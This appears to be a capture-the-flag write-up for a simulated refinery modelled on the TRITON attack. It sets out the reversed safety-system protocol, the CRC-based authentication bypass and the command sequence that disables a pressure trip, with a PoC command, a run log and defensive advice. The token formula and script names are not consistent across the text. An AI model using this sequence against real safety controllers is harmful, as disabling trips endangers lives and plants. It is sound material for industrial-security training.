# Last Line

**Category:** OT · **Difficulty:** Insane · **Protocol:** undocumented SIS engineering protocol · **Model:** TRITON / TRISIS (2017)

> Halcyon's R-201 hydrocracker is guarded by an independent safety instrumented system that opens a relief valve before the reactor reaches its rupture limit. The SIS speaks an undocumented engineering protocol, and all you have is one captured maintenance session. Drive R-201 above 70.0 bar and hold it there for 10 seconds.

Lab (VPN): SIS on `T:1502`, HMI and scorer on `http://T:8080/`. Handout: `incident-brief.md`, `capture.pcap`.

## Bug chain
| # | Weakness | Detail |
|---|---|---|
| 1 | The protocol can be reversed from one capture | Frames `5A 01 <op> <seq> <len u16 LE> <TLVs> <crc u16 LE>`, replies `op | 0x80` |
| 2 | Integrity is a CRC, not a MAC | CRC-16/CCITT-FALSE over the frame; wrong CRC = silently dropped |
| 3 | `IDENT` leaks the unit key | Reply TLV contains `HCX-SIS-R201` |
| 4 | Challenge/response uses the same CRC | token = CRC16(nonce ‖ unit key ‖ session code as u16 big-endian) |
| 5 | The operating mode is settable over the wire | `SET_MODE=PROGRAM` then `SET_TRIP enabled=0` (the TRITON keyswitch lesson) |

## Step by step
1. Open `capture.pcap`: TCP 1502, one session. Recover the frame layout and that replies set bit 0x80 on the opcode.
2. Identify the trailer as CRC-16/CCITT-FALSE (try common CRC-16 variants against the frames).
3. `IDENT` (0x10) → the unit key.
4. `GET_CHALLENGE` (0x20) → 4-byte nonce. `AUTH` (0x21) with CRC16(nonce ‖ key ‖ code). The captured pair shows the shape; the nonce is random, so compute it every time.
5. `SET_MODE` (0x30) = PROGRAM, `SET_TRIP` (0x31) enabled = 0.
6. The process keeps heating; with the trip off the relief never opens. After >70 bar for 10 s: `GET http://T:8080/api/flag`.

## One-command PoC (while connected to the lab VPN)
```
python3 solve.py https://<instance>.euN.ctf.bracken.sh --code NNNN
```
[`poc.py`](poc.py) is the reversed client (framing, CRC, IDENT, auth, mode, trip, wait).

Tested run:
```
[*] target 10.13.5.10
[*] unit key: HCX-SIS-R201
[+] authenticated (token = CRC16(nonce || unit_key))
[+] PROGRAM mode set, high-high trip DISABLED
    pressure=46.1 bar relief=closed trip_en=False hold=0.0/10
    pressure=48.1 bar relief=closed trip_en=False hold=0.0/10
    pressure=49.9 bar relief=closed trip_en=False hold=0.0/10
    pressure=51.7 bar relief=closed trip_en=False hold=0.0/10
    pressure=53.5 bar relief=closed trip_en=False hold=0.0/10
    pressure=55.5 bar relief=closed trip_en=False hold=0.0/10
    pressure=57.3 bar relief=closed trip_en=False hold=0.0/10
    pressure=59.1 bar relief=closed trip_en=False hold=0.0/10
    pressure=60.9 bar relief=closed trip_en=False hold=0.0/10
    pressure=62.7 bar relief=closed trip_en=False hold=0.0/10
    pressure=64.6 bar relief=closed trip_en=False hold=0.0/10
    pressure=66.4 bar relief=closed trip_en=False hold=0.0/10
    pressure=68.2 bar relief=closed trip_en=False hold=0.0/10
    pressure=70.0 bar relief=closed trip_en=False hold=0.2/10
    pressure=72.0 bar relief=closed trip_en=False hold=2.4/10
    pressure=73.8 bar relief=closed trip_en=False hold=4.4/10
    pressure=75.6 bar relief=closed trip_en=False hold=6.4/10
    pressure=77.4 bar relief=closed trip_en=False hold=8.4/10
    pressure=79.4 bar relief=closed trip_en=False hold=10.6/10
[+] FLAG: OVERPASS{local_halcyon_sis_flag_2f7829}
[+] flag: OVERPASS{local_halcyon_sis_flag_2f7829}
```

## What a solve leaves
SIS log: IDENT, GET_CHALLENGE, AUTH ok, SET_MODE PROGRAM, SET_TRIP 0; pressure above 70 bar; scorer `/api/flag`.

## Defender's view
A physical keyswitch for PROGRAM mode, cryptographic authentication (not CRCs), and alerting on any safety-logic or mode change.
